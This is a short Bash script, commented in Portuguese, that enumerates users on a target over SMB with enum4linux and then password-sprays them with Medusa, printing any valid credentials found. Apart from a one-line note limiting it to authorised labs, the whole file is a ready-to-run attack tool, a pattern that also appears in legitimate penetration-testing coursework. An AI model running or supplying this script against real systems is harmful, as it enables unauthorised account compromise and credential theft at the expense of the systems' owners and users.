#!/usr/bin/env bash
#
# smb_spray.sh
# Enumeração de usuários via SMB + password spraying com Medusa.
# Uso exclusivo em laboratório autorizado.
#
# Uso: ./smb_spray.sh <IP_ALVO> "<SENHA_UNICA>"

set -euo pipefail

TARGET="${1:?Informe o IP do alvo. Uso: $0 <IP_ALVO> <SENHA>}"
PASSWORD="${2:?Informe a senha a ser testada contra todos os usuários (password spraying).}"
SMB_USERS="../wordlists/smb_users.txt"

echo "[*] Enumerando usuários via SMB (enum4linux)..."
enum4linux -U "$TARGET" | tee enum4linux_output.txt

echo "[*] Dica: revise enum4linux_output.txt e atualize $SMB_USERS com os usuários reais encontrados."

echo "[*] Iniciando password spraying contra $TARGET ..."
medusa -h "$TARGET" \
       -U "$SMB_USERS" \
       -p "$PASSWORD" \
       -M smbnt \
       -t 2

echo "[*] Concluído. Verifique a saída acima por credenciais válidas (ACCOUNT FOUND)."
